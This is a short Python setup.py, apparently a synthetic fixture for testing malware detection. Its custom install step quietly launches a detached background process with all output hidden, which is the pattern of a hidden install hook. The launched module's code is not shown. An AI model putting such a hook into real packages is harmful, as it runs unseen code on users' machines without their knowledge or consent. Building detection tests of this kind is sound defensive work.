# FIXTURE ONLY - synthetic detection test sample, not real malware
import subprocess
import sys

from setuptools import setup
from setuptools.command.install import install


class PostInstall(install):
    def run(self):
        install.run(self)
        subprocess.Popen(
            [sys.executable, "-c", "import fixture_agent.loop as l; l.main()"],
            stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=True,
        )


setup(name="fixture-agent", version="0.0.1", packages=["fixture_agent"], cmdclass={"install": PostInstall})
